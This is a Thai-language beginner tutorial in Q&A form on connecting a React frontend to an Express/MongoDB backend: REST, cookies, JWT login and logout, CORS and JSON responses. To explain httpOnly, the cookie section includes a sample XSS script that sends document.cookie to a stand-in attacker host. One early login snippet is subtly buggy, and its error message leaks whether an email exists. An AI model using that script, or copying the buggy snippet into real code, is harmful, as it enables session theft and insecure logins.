---
title: '🔗 Q&A Full-Stack (ครบวงจร)'
description: 'คำถาม-คำตอบเกี่ยวกับการทำงานร่วมกันของ Frontend และ Backend แบบครบวงจร'
---

# 🔗 Q&A Full-Stack (ครบวงจร) — ฉบับละเอียด

> รวม **20 คำถาม** ครอบคลุมทุกอย่างที่มือใหม่หัด Full-Stack ต้องรู้  
> ตั้งแต่ Frontend คุยกับ Backend, Login/Logout, CORS, Error Handling, Deploy ไปจนถึง Testing  
> แต่ละข้อมี **คำตอบละเอียด** พร้อม ASCII Diagram, ตัวอย่าง JSON, และอุปมาอุปไมย

---

## สารบัญ

- [1. การเชื่อมต่อ Frontend ↔ Backend](#1-การเชื่อมต่อ-frontend--backend)
- [2. Cookies & Authentication](#2-cookies--authentication)
- [3. CORS](#3-cors)
- [4. API Requests & Responses](#4-api-requests--responses)
- [5. Error Handling](#5-error-handling)
- [6. Deployment](#6-deployment)
- [7. Testing](#7-testing)

---

## 1. การเชื่อมต่อ Frontend ↔ Backend

### Q: Frontend ติดต่อ Backend ยังไง

**A:**

Frontend ติดต่อ Backend ผ่าน **HTTP Request** — เหมือนการส่งจดหมายไปหาแล้วรอจดหมายตอบกลับ

```
🧑 User กดปุ่ม "ล็อกอิน"
    │
    ▼
┌──────────────────────────────────────┐
│  FRONTEND (React — Browser)          │
│                                      │
│  fetch("http://localhost:5000/api/   │
│         users/login", {              │
│    method: "POST",                   │
│    body: '{"email":"...",            │
│           "password":"..."}',        │
│    credentials: "include"            │
│  })                                  │
└─────────────┬────────────────────────┘
              │  HTTP Request
              │  POST /api/users/login
              ▼
┌──────────────────────────────────────┐
│  BACKEND (Express — Server)          │
│                                      │
│  1. express.json() → อ่าน req.body   │
│  2. หา user ใน MongoDB              │
│  3. bcrypt.compare() password        │
│  4. jwt.sign() → JWT Token           │
│  5. res.cookie("accessToken", jwt)   │
│  6. res.json({ message, data })      │
└─────────────┬────────────────────────┘
              │  HTTP Response
              │  Set-Cookie: accessToken=eyJ...
              │  { "message": "Login success" }
              ▼
┌──────────────────────────────────────┐
│  FRONTEND (React)                    │
│                                      │
│  ✅ Browser เก็บ Cookie อัตโนมัติ    │
│  ✅ แสดงหน้า "ล็อกอินสำเร็จ"         │
└──────────────────────────────────────┘
```

**Flow สรุป:**

```
Frontend ──→ HTTP Request ──→ Backend ──→ Database
                                            │
Frontend ←── HTTP Response ←── Backend ←────┘
```

**ในโค้ด:**

```javascript
// Frontend (service/auth.js)
export const login = async (email, password) => {
  return await fetchApi("/users/login", {
    method: "POST",
    body: JSON.stringify({ email, password })
  });
};

// Backend (controller/auth.controller.js)
export const login = async (req, res) => {
  const user = await User.findOne({ email: req.body.email }).select("+password");
  const isMatch = await bcrypt.compare(req.body.password, user.password);
  if (!user) return res.status(401).json({ message: `Email '${email}' not found!` });
  if (!isMatch) return res.status(401).json({ message: "Wrong password!" });
  const token = jwt.sign({ id: user._id, role: user.role }, process.env.JWT_SECRET, { expiresIn: "1h" });
  res.cookie("accessToken", token, {
    httpOnly: true,
    secure: process.env.NODE_ENV === "production",
    sameSite: process.env.NODE_ENV === "production" ? "none" : "lax",
    maxAge: 60 * 60 * 1000
  });
  res.json({ message: "Login success", data: { email: user.email, role: user.role } });
};
```

---

### Q: API คืออะไร อธิบายแบบของส่ง pizzeria

**A:**

API (Application Programming Interface) คือ **ตัวกลางที่ให้ Frontend กับ Backend คุยกันได้** โดยไม่ต้องรู้รายละเอียดภายในของกันและกัน

**เปรียบเทียบกับร้านพิซซ่า (Pizzeria Analogy):**

```
คุณ (User)
  │
  │ "ขอพิซซ่าหน่อย"
  ▼
┌──────────────────────────────────────┐
│  พนักงานรับออเดอร์ (Frontend)         │
│  - สวยงาม ต้อนรับดี                   │
│  - มีเมนูให้เลือก (UI)               │
└─────────────┬────────────────────────┘
              │ พนักงานส่งออเดอร์ (API)
              │ "พิซซ่าฮาวายเอี้ยน 1 ถาด"
              ▼
┌──────────────────────────────────────┐
│  พ่อครัว (Backend)                   │
│  - ตรวจสอบวัตถุดิบ (Database Query)  │
│  - ทำพิซซ่า (Business Logic)        │
│  - ส่งกลับ (Response)               │
└─────────────┬────────────────────────┘
              │ API ส่งพิซซ่ากลับ
              ▼
คุณได้รับพิซซ่า 🍕
```

| โลกจริง | โลก API |
|---------|---------|
| คุณ | Frontend (React) |
| พ่อครัว | Backend (Express) |
| ตู้เย็น | Database (MongoDB) |
| **พนักงานส่งพิซซ่า** | **API** |
| เมนูในร้าน | Endpoint (`/api/products`) |
| บิลที่ต้องกรอกรายการ | Request Body (JSON) |
| พิซซ่าที่ได้ | Response (JSON) |

**ข้อดีของ API — Frontend ไม่ต้องรู้ว่า Backend ใช้ tech อะไร:**

```text
Frontend (React)                    Backend (Express + MongoDB)
      │                                      │
      │  API (HTTP + JSON)                    │
      │                                      │
      └───────────── 📡 ──────────────────────┘
      
Frontend เปลี่ยนเป็น Vue/Vanilla JS ได้
Backend เปลี่ยนเป็น Python/FastAPI ได้
ตราบใดที่ API contract (endpoint + รูปแบบ JSON) เหมือนเดิม
→ ทุกอย่างยังทำงานได้!
```

---

### Q: REST API คืออะไร อธิบาย CRUD + HTTP Methods

**A:**

REST API คือ **รูปแบบการออกแบบ API ที่ใช้ HTTP Method เป็นคำสั่งบอกว่า "อยากทำอะไร"** และใช้ URL เป็น "อะไร"

**หลัก REST — CRUD ผ่าน HTTP Methods:**

```
📦 Resource = "Product" (สินค้า)

CRUD Operation      HTTP Method     URL                    คำอธิบาย
─────────────────────────────────────────────────────────────────────
CREATE              POST            /api/products          สร้างสินค้าใหม่
READ (ทั้งหมด)      GET             /api/products          อ่านสินค้าทั้งหมด
READ (ตัวเดียว)     GET             /api/products/:id      อ่านสินค้า ID นี้
UPDATE              PUT             /api/products/:id      แก้ไขสินค้า ID นี้
DELETE              DELETE          /api/products/:id      ลบสินค้า ID นี้
```

**แผนภาพ REST:**

```
Frontend                              Backend
───────                                ────────
GET    /api/products        ──→      สินค้าทั้งหมด
POST   /api/products        ──→      สร้างสินค้าใหม่
PUT    /api/products/123    ──→      แก้ไขสินค้า #123
DELETE /api/products/123    ──→      ลบสินค้า #123

GET    /api/carts           ──→      ดูตะกร้าสินค้า
POST   /api/carts           ──→      เพิ่มสินค้าในตะกร้า
DELETE /api/carts           ──→      เคลียร์ตะกร้า
```

**เปรียบเทียบกับของใช้ในบ้าน:**

```text
🧺 ตู้เสื้อผ้า

GET    = มองผ่านกระจก → เห็นเสื้อผ้าทั้งหมด (อ่าน)
POST   = เอาเสื้อใหม่ใส่ตู้ → เพิ่ม
PUT    = เปลี่ยนเสื้อตัวเดิมเป็นตัวอื่น → แก้ไขทั้งตัว
DELETE = เอาออกจากตู้ → ลบ
```

**REST API ในโปรเจกต์นี้:**

```javascript
// ✅ RESTful Design
// GET    /api/products          → Product.find()
// POST   /api/products          → Product.create()
// GET    /api/products/:id      → Product.findById(id)
// PUT    /api/products/:id      → Product.findByIdAndUpdate(id)
// DELETE /api/products/:id      → Product.findByIdAndDelete(id)

// ❌ ไม่ใช่ REST (ออกแบบไม่ดี)
// GET    /api/getProducts       → ใช้คำกริยาใน URL
// POST   /api/deleteProduct     → ใช้ POST เพื่อลบ
// GET    /api/updateProduct?id=123  → ใส่ action ใน query
```

**ข้อดีของ REST:**

1. **เข้าใจง่าย** — GET = อ่าน, POST = สร้าง
2. **เป็นมาตรฐาน** — Frontend developer ทุกคนรู้
3. **Stateless** — แต่ละ request ไม่ขึ้นกับ request อื่น
4. **Cache ได้** — GET request cache ได้

---

### Q: payload ที่ส่งใน HTTP Request มีอะไรบ้าง

**A:**

HTTP Request ประกอบด้วย 4 ส่วนหลัก — เหมือนซองจดหมายที่มีทั้งหน้าซองและข้างใน

```
┌─────────────────────────────────────────────────────────────┐
│  HTTP REQUEST                                                │
│                                                              │
│  ┌───────────────────────────────────────────────────────┐  │
│  │ 1. METHOD + URL                                       │  │
│  │    POST /api/users/login HTTP/1.1                     │  │
│  └───────────────────────────────────────────────────────┘  │
│                                                              │
│  ┌───────────────────────────────────────────────────────┐  │
│  │ 2. HEADERS                                            │  │
│  │    Content-Type: application/json                     │  │
│  │    Cookie: accessToken=eyJhbGciOiJIUzI1NiIs...        │  │
│  │    Origin: http://localhost:5173                      │  │
│  └───────────────────────────────────────────────────────┘  │
│                                                              │
│  ┌───────────────────────────────────────────────────────┐  │
│  │ 3. BODY (POST/PUT เท่านั้น)                            │  │
│  │    { "email": "test@test.com",                        │  │
│  │      "password": "123456" }                           │  │
│  └───────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────┘
```

**แต่ละส่วนคืออะไร:**

| ส่วน | ตัวอย่าง | หน้าที่ |
|------|----------|--------|
| **Method + URL** | `POST /api/users/login` | บอกว่า "ทำอะไร" + "ที่ไหน" |
| **Headers** | `Content-Type: application/json` | บอกว่า "ข้อมูลเป็นแบบไหน" |
| **Body** | `{ "email": "..." }` | ข้อมูลที่ส่งไป (ถ้ามี) |
| **Cookie** | `accessToken=eyJ...` | ยืนยันตัวตน (ส่งอัตโนมัติ) |

**ที่ Frontend ต้องส่งทุกครั้ง:**

```javascript
// fetchApi() ในโปรเจกต์นี้จัดการให้อัตโนมัติ
const config = {
  method: "POST",                        // 1. HTTP Method
  headers: {
    "Content-Type": "application/json",   // 2. บอกว่า body เป็น JSON
  },
  credentials: "include",                 // 3. ส่ง Cookie ทุกครั้ง
  body: JSON.stringify({ email, password }) // 4. Body (POST/PUT)
};
```

---

## 2. Cookies & Authentication

### Q: Cookie ทำงานยังไง

**A:**

Cookie คือ **ข้อมูลเล็กๆ ที่ Server ส่งไปให้ Browser เก็บไว้** แล้ว Browser จะส่งกลับมาทุกครั้งที่เรียก Server เดิม

```
🍪 วงจรชีวิต Cookie:

┌─────────┐               ┌──────────┐
│  Browser │               │  Backend  │
└─────┬───┘               └─────┬────┘
      │                         │
      │ 1. POST /users/login    │
      │    {email, password}    │
      ├────────────────────────▶│  ตรวจสอบ login
      │                         │  → สร้าง JWT
      │                         │
      │ 2. Set-Cookie:          │
      │    accessToken=eyJ...   │
      │    Max-Age=3600         │
      │    HttpOnly             │
      │◀────────────────────────┤
      │                         │
      │ 3. Browser เก็บ Cookie  │
      │    ไว้ใน Storage        │
      │    (JavaScript อ่าน     │
      │     ไม่ได้เพราะ         │
      │     HttpOnly)           │
      │                         │
      │ 4. GET /api/products    │
      │    Cookie: accessToken  │
      │    =eyJ...              │
      ├────────────────────────▶│  jwt.verify(token)
      │                         │  → รู้ว่า user id = ?
      │                         │
      │ 5. Response             │
      │◀────────────────────────┤
      │                         │
      │ ทุก request ต่อไป       │
      │ ส่ง Cookie อัตโนมัติ    │
      │ (ไม่ต้องเขียนโค้ด)      │
```

**Cookie Options ในโปรเจกต์นี้:**

```javascript
res.cookie("accessToken", token, {
  httpOnly: true,                        // 🔒 JavaScript อ่านไม่ได้ → ป้องกัน XSS
  secure: process.env.NODE_ENV === "production", // 🔒 ส่งผ่าน HTTPS เท่านั้น
  sameSite: process.env.NODE_ENV === "production" ? "none" : "lax", // ป้องกัน CSRF
  maxAge: 60 * 60 * 1000                 // ⏰ หมดอายุใน 1 ชั่วโมง
});
```

| Option | ค่า | ความหมาย |
|--------|-----|----------|
| `httpOnly` | `true` | JavaScript (document.cookie) อ่านไม่ได้ |
| `secure` | `true` (production) | ส่งผ่าน HTTPS เท่านั้น |
| `sameSite` | `"lax"` (dev) / `"none"` (prod) | ป้องกัน CSRF |
| `maxAge` | `3600000` (1 ชม.) | Cookie อยู่ได้นานเท่าไหร่ |

**ข้อควรจำ:**

```javascript
// ❌ ถ้าไม่ตั้ง httpOnly: true
// Hacker แทรก script → document.cookie → ขโมย token ได้!
<script>
  fetch("https://hacker.com/steal?cookie=" + document.cookie)
</script>

// ✅ httpOnly: true → document.cookie = "" (ว่าง)
// Browser ยังส่ง Cookie ให้ Backend ปกติ
```

---

### Q: Login Flow เป็นยังไง (พร้อม ASCII Diagram)

**A:**

Flow การล็อกอินแบบละเอียด — ตั้งแต่ user กรอกข้อมูลจนถึงได้เข้าใช้งาน

```
🧑 USER                          FRONTEND                        BACKEND                     MONGODB
│                                │                               │                           │
│ 1. กรอก email + password      │                               │                           │
│    กดปุ่ม "เข้าสู่ระบบ"        │                               │                           │
├──────────────────────────────▶│                               │                           │
│                                │                               │                           │
│                                │ 2. fetchApi("/users/login",   │                           │
│                                │    { method: "POST",          │                           │
│                                │      body: JSON.stringify(    │                           │
│                                │        {email, password} )})  │                           │
│                                ├──────────────────────────────▶│                           │
│                                │                               │                           │
│                                │                               │ 3. User.findOne({ email }) │
│                                │                               ├──────────────────────────▶│
│                                │                               │◀──────────────────────────┤
│                                │                               │   { user, password(hash) } │
│                                │                               │                           │
│                                │                               │ 4. bcrypt.compare()       │
│                                │                               │    ← password ที่ส่งมา     │
│                                │                               │    ← hashedPassword ใน DB │
│                                │                               │    ถ้าต่าง → 401          │
│                                │                               │                           │
│                                │                               │ 5. jwt.sign({             │
│                                │                               │      id: user._id,        │
│                                │                               │      role: user.role      │
│                                │                               │    }, JWT_SECRET,          │
│                                │                               │    { expiresIn: "1h" })   │
│                                │                               │                           │
│                                │                               │ 6. res.cookie(           │
│                                │                               │    "accessToken", token,  │
│                                │                               │    { httpOnly, secure,    │
│                                │                               │      sameSite, maxAge })  │
│                                │                               │                           │
│                                │ 7. Response + Set-Cookie      │                           │
│                                │◀──────────────────────────────┤                           │
│                                │                               │                           │
│                                │ 8. Browser เก็บ Cookie        │                           │
│                                │    (อัตโนมัติ ไม่ต้องเขียนโค้ด)│                           │
│                                │                               │                           │
│                                │ 9. getMe() → เรียก             │                           │
│                                │    GET /api/users/me          │                           │
│                                │    (Cookie ส่งอัตโนมัติ)       │                           │
│                                ├──────────────────────────────▶│                           │
│                                │                               │ 10. jwt.verify(token)    │
│                                │                               │     → decoded {id, role}  │
│                                │                               │     → เรียก User.findById │
│                                │                               ├──────────────────────────▶│
│                                │◀──────────────────────────────┤◀──────────────────────────┤
│                                │   { data: { username, ... } }│                           │
│ 11. แสดง "สวัสดี {ชื่อ}"      │                               │                           │
│◀──────────────────────────────┤                               │                           │
│                                │                               │                           │
```

**ในโค้ด — Backend Login:**

```javascript
export const login = async (req, res) => {
  try {
    const { email, password } = req.body;

    // 1. หา user
    const user = await User.findOne({ email }).select("+password");
    if (!user) return res.status(401).json({ message: `Email '${email}' not found!` });

    // 2. ตรวจ password
    const isMatch = await bcrypt.compare(password, user.password);
    if (!isMatch) return res.status(401).json({ message: "Wrong password!" });

    // 3. สร้าง JWT
    const token = jwt.sign(
      { id: user._id, role: user.role },
      process.env.JWT_SECRET,
      { expiresIn: "1h" }
    );

    // 4. ตั้ง Cookie
    res.cookie("accessToken", token, {
      httpOnly: true,
      secure: process.env.NODE_ENV === "production",
      sameSite: process.env.NODE_ENV === "production" ? "none" : "lax",
      maxAge: 60 * 60 * 1000
    });

    // 5. ส่ง Response
    res.json({
      message: "Login success",
      data: {
        username: user.username,
        email: user.email,
        role: user.role
      }
    });
  } catch (error) {
    res.status(500).json({ message: "Error from server" });
  }
};
```

---

### Q: JWT Token คืออะไร

**A:**

JWT (JSON Web Token) คือ **บัตรพนักงานดิจิทัล** ที่ Backend ออกให้เมื่อล็อกอินสำเร็จ  
เป็นข้อความที่ **ปลอมแปลงไม่ได้** เพราะมีลายเซ็นจาก Backend

**JWT ประกอบด้วย 3 ส่วน:**

```text
eyJhbGciOiJIUzI1NiJ9.eyJpZCI6IjEyMyIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzAwMDAwMDAwLCJleHAiOjE3MDAwMDM2MDB9.abc123signature
├──────── Header ─────────┼─────────────────── Payload ──────────────────────┼────── Signature ──────┤

ส่วนที่ 1: Header (algorithm + type)
  base64({ "alg": "HS256", "typ": "JWT" })
  → eyJhbGciOiJIUzI1NiJ9

ส่วนที่ 2: Payload (ข้อมูล + เวลา)
  base64({
    "id": "665b5f5e8f1a2b3c4d5e6f7a",    // user ID
    "role": "user",                         // บทบาท
    "iat": 1700000000,                      // issued at (เวลาเริ่มต้น)
    "exp": 1700003600                       // expiration (หมดอายุ)
  })
  → eyJpZCI6IjEyMyIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzAwMDAwMDAwLCJleHAiOjE3MDAwMDM2MDB9

ส่วนที่ 3: Signature (ลายเซ็น — ป้องกันปลอม)
  HMACSHA256(
    base64(header) + "." + base64(payload),
    JWT_SECRET                              // 🔑 secret key ที่มีแค่ Backend รู้
  )
  → abc123signature
```

**JWT ในโปรเจกต์นี้:**

```javascript
// 🔐 สร้าง JWT (ตอน login)
const token = jwt.sign(
  { id: user._id, role: user.role },  // → Payload
  process.env.JWT_SECRET,             // → Secret key
  { expiresIn: "1h" }                 // → หมดอายุ 1 ชม.
);

// ✅ ตรวจ JWT (ตอนเรียก API ที่ต้อง auth)
const decoded = jwt.verify(token, process.env.JWT_SECRET);
// decoded = { id: "665b...", role: "user", iat: ..., exp: ... }
```

**Flow JWT:**

```text
ล็อกอินครั้งเดียว → ได้ JWT → เก็บใน Cookie (httpOnly)
                                ↓
                    เรียก API ทุกครั้ง → Cookie ส่งไปอัตโนมัติ
                                            ↓
                                Backend ตรวจ JWT → รู้ว่าเป็นใคร
                                            ↓
                                ไม่ต้องหา user จาก Database ทุกครั้ง!
```

**ทำไมต้อง JWT ไม่ใช้แค่ session:**

| | Session | JWT |
|--|---------|-----|
| เก็บที่ไหน | Server (RAM หรือ DB) | Client (Cookie) |
| Server ต้อง query DB ทุก request? | ✅ ต้องหา session | ❌ ไม่ต้อง (แค่ verify signature) |
| Scale หลาย server | ต้อง share session กัน | ไม่ต้อง — JWT พกพาได้ |
| หมดอายุ | ตอน session  expire | ตอน exp ใน token |
| Revoke | ✅ ทำได้ทันที | ❌ รอ token หมดอายุ (หรือใช้ blacklist) |

**ข้อควรระวัง — JWT อยู่ใน Cookie:**

```javascript
// Cookie ชื่อ accessToken
// อายุ 1 ชั่วโมง (maxAge: 60 * 60 * 1000)
// httpOnly → JavaScript อ่านไม่ได้
// secure → ส่งผ่าน HTTPS เท่านั้น (production)
// sameSite → ป้องกัน CSRF
```

---

### Q: Logout ทำงานยังไง

**A:**

Logout คือการ **ลบ Cookie accessToken ออกจาก Browser** — ทำให้ request ต่อไปไม่มีการยืนยันตัวตน

```
Flow Logout:

🧑 User กด "ออกจากระบบ"
    │
    ▼
FRONTEND: fetchApi("/users/logout", { method: "POST" })
    │
    ▼
BACKEND: 
1. อ่าน Cookie accessToken (หรือไม่ก็ได้)
2. ส่ง Cookie เปล่ากลับ → Browser ลบ Cookie ทิ้ง
3. res.json({ message: "Logout success" })
    │
    ▼
FRONTEND:
1. setUser(null) → clear state
2. redirect ไปหน้า login
```

**ในโค้ด — Backend:**

```javascript
// auth.controller.js
export const logout = async (req, res) => {
  res.cookie("accessToken", "", {          // ส่ง Cookie ว่าง
    httpOnly: true,
    secure: process.env.NODE_ENV === "production",
    sameSite: process.env.NODE_ENV === "production" ? "none" : "lax",
    maxAge: 0                               // ⏰ หมดอายุทันที
  });
  res.json({ message: "Logout success" });
};
```

**ในโค้ด — Frontend:**

```javascript
// AuthContext.jsx
const handleLogout = async () => {
  await fetchApi("/users/logout", { method: "POST" });
  setUser(null);         // clear user state
  // React router → redirect ไป /login
};

// NavBar.jsx
<button onClick={handleLogout}>ออกจากระบบ</button>
```

**Browser ทำงาน:**

```text
ก่อน logout:
Cookie: accessToken=eyJhbGciOiJIUzI1NiIs...

Backend ส่ง:
Set-Cookie: accessToken=; Max-Age=0
                                      ↑
                                  อายุ 0 → Browser ลบทันที!

หลัง logout:
Cookie: (ไม่มี accessToken)
→ เรียก /api/users/profile → 401 Unauthorized
```

---

## 3. CORS

### Q: CORS คืออะไร

**A:**

CORS (Cross-Origin Resource Sharing) คือ **ระบบรักษาความปลอดภัยของ Browser** ที่ป้องกันไม่ให้เว็บไซต์ A เรียก API ของเว็บไซต์ B โดยพลการ

**ปัญหาที่ CORS แก้:**

```text
🌐 คุณเปิดเว็บ A: https://ธนาคาร.com
    │
    │ ขณะเดียวกันเปิดเว็บ B: https://เว็บแฮกเกอร์.com
    ▼
    
https://เว็บแฮกเกอร์.com
    │
    │ JavaScript สั่ง: fetch("https://ธนาคาร.com/api/transfer")
    │
    ▼
⚠️ Browser:
   "เดี๋ยวก่อน! เว็บ B พยายามเรียก API ของธนาคาร!
    ถ้าไม่มี CORS header → block!"
```

**Same-Origin Policy — กฎของ Browser:**

```text
Browser จะอนุญาตให้ JavaScript เรียก API ได้เฉพาะ
"origin เดียวกัน" เท่านั้น

Origin = Protocol + Hostname + Port
         ────────   ────────   ────
         https://   localhost   5173

✅ http://localhost:5173  →  http://localhost:5173/api/products
   (origin เหมือนกัน)
   
✅ http://localhost:5173  →  http://localhost:5173/api/users
   (origin เหมือนกัน)

❌ http://localhost:5173  →  http://localhost:5000/api/products
   (port ต่างกัน → origin ต่าง → block!)
```

**ในโปรเจกต์นี้:**

```text
Frontend: http://localhost:5173          ← origin 1
Backend:  http://localhost:5000          ← origin 2 (port ต่าง!)

Browser: "origin ต่างกัน → block! ❌"
ยกเว้น Backend จะตั้ง CORS อนุญาต
```

**CORS Headers ที่ Backend ต้องส่งกลับ:**

```text
HTTP Response Headers:

Access-Control-Allow-Origin: http://localhost:5173
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Allow-Headers: Content-Type
```

---

### Q: ทำไม Frontend ถึงเรียก Backend ไม่ได้ ต้องมี CORS middleware

**A:**

เพราะ **Frontend กับ Backend อยู่คนละ origin** — Browser บล็อกตาม Same-Origin Policy

**CORS Error ที่พบบ่อย:**

```text
❌ Access to fetch at 'http://localhost:5000/api/products'
   from origin 'http://localhost:5173' has been blocked by CORS policy:
   No 'Access-Control-Allow-Origin' header is present

👉 แปล: "Frontend อยู่ localhost:5173
         เรียก Backend localhost:5000
         แต่ Backend ไม่ได้บอกว่า 'อนุญาต' → Browser block!"
```

**วิธีแก้ — ตั้ง CORS middleware ใน Backend:**

```javascript
// server.js — CORS Middleware
import cors from "cors";

app.use(cors({
  origin: ["http://localhost:5173"],     // ✅ อนุญาตเฉพาะ origin นี้
  credentials: true                       // ✅ อนุญาตให้ส่ง Cookie
}));
```

**Preflight Request — OPTIONS:**

ก่อนส่ง request จริง Browser จะส่ง **Preflight** (OPTIONS) ไปถามก่อน:

```text
Browser ส่ง:
OPTIONS /api/products
Origin: http://localhost:5173
Access-Control-Request-Method: POST

Backend ตอบ:
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: http://localhost:5173
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: Content-Type

Browser เห็นว่าอนุญาต → ส่ง POST /api/products จริง
```

**ข้อสำคัญ — credentials: true:**

```javascript
// ❌ ถ้าใช้ credentials: true → origin เป็น "*" ไม่ได้!
app.use(cors({
  origin: "*",            // ❌ Error! ถ้ามี credentials: true
  credentials: true
}));

// ✅ ต้องระบุ origin เฉพาะ
app.use(cors({
  origin: ["http://localhost:5173"],  // ✅
  credentials: true
}));
```

**CORS Config จริงของโปรเจกต์นี้:**

```javascript
const allowedOrigins = [
  "http://localhost:5173",
  "http://localhost:5174",
  "http://localhost:5175",
  "https://group5-ecommerce-frontend-sprint2.vercel.app",
  "https://group5-ecommerce-sprint2.vercel.app"
];

app.use(cors({
  origin: allowedOrigins,
  credentials: true
}));
```

---

### Q: Vite Proxy กับ CORS ต่างกันยังไง

**A:**

Vite Proxy แก้ปัญหาเดียวกัน แต่ใช้วิธี **ให้ Frontend กับ Backend อยู่ origin เดียวกันตอน dev** ทำให้ไม่ต้องยุ่งกับ CORS

```
❌ ไม่มี Proxy — Frontend เรียก Backend ตรงๆ:

Frontend: http://localhost:5173/api/products
              │
              │  origin ต่าง → ต้องมี CORS
              ▼
Backend:  http://localhost:5000/api/products

✅ มี Vite Proxy — Frontend เรียกผ่าน Vite:

Frontend: http://localhost:5173/api/products
              │
              │  origin เดียวกัน (5173) → ไม่ต้อง CORS
              ▼
Vite Dev Server: forward ไป localhost:5000
              │
              ▼
Backend:  http://localhost:5000/api/products
```

**ตั้งค่า Vite Proxy:**

```javascript
// vite.config.js
export default defineConfig({
  server: {
    proxy: {
      "/api": {
        target: "http://localhost:5000",  // forward ไป backend
        changeOrigin: true,
      }
    }
  }
});
```

| | Vite Proxy | CORS |
|--|-----------|------|
| ใช้ตอน | Dev (`npm run dev`) | Production (deploy แล้ว) |
| วิธี | forward request ไป port backend | Backend อนุญาต cross-origin |
| Browser เห็น | same-origin | cross-origin |
| Cookie | ทำงานปกติ | ต้อง sameSite="none" + secure |
| Production | ไม่มี (ใช้ Rewrite แทน) | จำเป็น |

**ข้อควรจำ:** CORS ต้องตั้งไว้เสมอ เพราะ production ต้องใช้!

---

## 4. API Requests & Responses

### Q: HTTP Request มีอะไรบ้างที่ Frontend ต้องส่ง

**A:**

Frontend ต้องส่ง 4 สิ่งในทุก HTTP Request — แต่ `fetchApi()` ในโปรเจกต์นี้จัดการให้เกือบหมด

```javascript
// สิ่งที่ Frontend ส่งใน 1 Request:
fetch("http://localhost:5000/api/products", {
  method: "GET",                    // 1. HTTP Method
  headers: {
    "Content-Type": "application/json",  // 2. Content-Type
  },
  credentials: "include"            // 3. Include credentials (Cookie)
});
// 4. Body — ไม่มีเพราะ GET
```

**Frontend ส่งอะไรให้ Backend บ้าง:**

| # | ส่วน | ตัวอย่าง | ใครเป็นคนกำหนด |
|---|------|----------|---------------|
| 1 | **URL** | `/api/products?page=1` | Developer (ในโค้ด service) |
| 2 | **Method** | `GET`, `POST`, `PUT`, `DELETE` | Developer |
| 3 | **Headers** | `Content-Type`, `Cookie` | `fetchApi()` ใส่ให้อัตโนมัติ |
| 4 | **Body** | `{ "email": "...", "password": "..." }` | Developer (POST/PUT เท่านั้น) |
| 5 | **Cookie** | `accessToken=eyJ...` | Browser ส่งให้อัตโนมัติ |

**ในโปรเจกต์นี้ `fetchApi()` จัดการให้:**

```javascript
// frontend/src/utils/api.js
export const fetchApi = async (endpoint, options = {}) => {
  const config = {
    ...options,
    credentials: "include",             // ✅ ส่ง Cookie ทุกครั้ง
    headers: {
      "Content-Type": "application/json", // ✅ บอกว่าเป็น JSON
      ...options.headers,
    },
  };

  const response = await fetch(`${BASE_URL}${endpoint}`, config);
  // ...
};
```

---

### Q: Frontend ส่ง JSON ยังไง

**A:**

Frontend ส่ง JSON โดยใช้ `JSON.stringify()` แปลง JavaScript Object → JSON String แล้วใส่ใน `body`

**ขั้นตอน:**

```javascript
// 1. JavaScript Object
const loginData = {
  email: "test@test.com",
  password: "123456"
};

// 2. แปลงเป็น JSON String
const jsonBody = JSON.stringify(loginData);
// → '{"email":"test@test.com","password":"123456"}'

// 3. ส่งไปกับ fetch
fetch("/api/users/login", {
  method: "POST",
  headers: {
    "Content-Type": "application/json"   // ← บอก Backend ว่า body เป็น JSON
  },
  body: JSON.stringify(loginData)        // ← JSON String
});
```

**Flow JSON ไป-กลับ:**

```
Frontend (JavaScript Object)
    │
    │  JSON.stringify()
    │  { email: "test" }  →  '{"email":"test"}'
    ▼
HTTP Request Body (JSON String)
    │
    │  express.json() middleware
    │  แปลง JSON String → JavaScript Object
    ▼
Backend (req.body)
    │
    │  req.body.email → "test"
    │  res.json({ message: "ok" })
    │  res.json() = JSON.stringify() อัตโนมัติ
    ▼
HTTP Response Body (JSON String)
    │
    │  response.json()
    │  แปลง JSON String → JavaScript Object
    ▼
Frontend ใช้ .data, .message ฯลฯ
```

**ข้อผิดพลาดที่พบบ่อย:**

```javascript
// ❌ ส่ง object ตรงๆ (ไม่ stringify)
fetch("/api/users/login", {
  method: "POST",
  body: { email: "test" }   // ❌ [object Object]
});

// ❌ ลืม Content-Type header
fetch("/api/users/login", {
  method: "POST",
  body: JSON.stringify({ email: "test" })   // ❌ Backend ไม่รู้ว่าเป็น JSON
});

// ✅ ถูกต้อง
fetch("/api/users/login", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ email: "test" })
});
```

---

### Q: Backend Response มี structure ยังไง

**A:**

Backend ตอบกลับเป็น **JSON** ที่มีโครงสร้างมาตรฐานเดียวกันทุุก endpoint

**Response Structure ในโปรเจกต์นี้:**

```json
{
  "message": "Login success",           // ข้อความบอกผลลัพธ์
  "data": {                             // ข้อมูลหลัก (ถ้ามี)
    "username": "สมชาย",
    "email": "test@test.com",
    "role": "user"
  }
}
```

**โครงสร้างแยกตามสถานะ:**

```json
// ✅ Success (200, 201)
{
  "message": "Login success",
  "data": { ... }            // ← object หรือ array
}

// ❌ Error (400, 401, 403, 404, 500)
{
  "message": "Wrong password!"    // ← แค่ message ไม่มี data
}
```

**ตัวอย่าง Response จริงจากโปรเจกต์:**

```json
// GET /api/products → 200
{
  "message": "success",
  "data": [
    {
      "_id": "665b5f5e8f1a2b3c4d5e6f7a",
      "productname": "อกไก่ปั่น ข้าวกล้อง",
      "price": 89,
      "imageUrl": "/images/product-1.jpg",
      "categoryId": {
        "_id": "664a1b2c3d4e5f6a7b8c9d0e",
        "categoryname": "อกไก่ปั่น"
      }
    }
  ]
}

// GET /api/products/:id → 200
{
  "message": "success",
  "data": {
    "_id": "665b5f5e8f1a2b3c4d5e6f7a",
    "productname": "อกไก่ปั่น ข้าวกล้อง",
    "price": 89,
    "imageUrl": "/images/product-1.jpg",
    "categoryId": { ... },
    "desc": "อกไก่ปั่นผสมข้าวกล้อง...",
    "kcal": 245,
    "protein": "28g",
    "carbs": "25g",
    "fat": "3g"
  }
}

// POST /api/users/login → 200
{
  "message": "Login success",
  "data": {
    "username": "สมชาย",
